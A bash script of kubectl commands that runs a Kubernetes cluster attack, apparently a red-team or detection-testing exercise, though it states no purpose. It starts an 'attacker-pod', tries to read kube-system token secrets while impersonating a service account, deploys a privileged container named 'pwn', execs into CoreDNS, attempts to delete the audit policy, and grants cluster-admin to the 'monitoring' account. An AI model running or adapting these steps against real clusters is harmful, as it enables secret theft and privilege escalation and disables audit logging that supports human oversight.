#!/bin/bash
set -e

kubectl create ns secure-ops --dry-run=client -o yaml | kubectl apply -f -
kubectl config set-context --current --namespace=secure-ops

kubectl create sa monitoring --dry-run=client -o yaml | kubectl apply -f -

kubectl run attacker-pod \
  --image=alpine \
  --command -- sleep 3600

kubectl auth can-i get secrets \
  --as=system:serviceaccount:secure-ops:monitoring

kubectl get secret -n kube-system \
  $(kubectl get secrets -n kube-system | grep default-token | head -n1 | awk '{print $1}') \
  --as=system:serviceaccount:secure-ops:monitoring || true

cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
  namespace: secure-ops
spec:
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
  restartPolicy: Never
EOF

kubectl exec -n kube-system \
  $(kubectl get pods -n kube-system | grep coredns | awk '{print $1}' | head -n1) \
  -- cat /etc/resolv.conf || true

kubectl delete -f /etc/kubernetes/audit-policy.yaml --as=admin || true

cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: escalate-binding
  namespace: secure-ops
subjects:
- kind: ServiceAccount
  name: monitoring
  namespace: secure-ops
roleRef:
  kind: ClusterRole
  name: cluster-admin
  apiGroup: rbac.authorization.k8s.io
EOF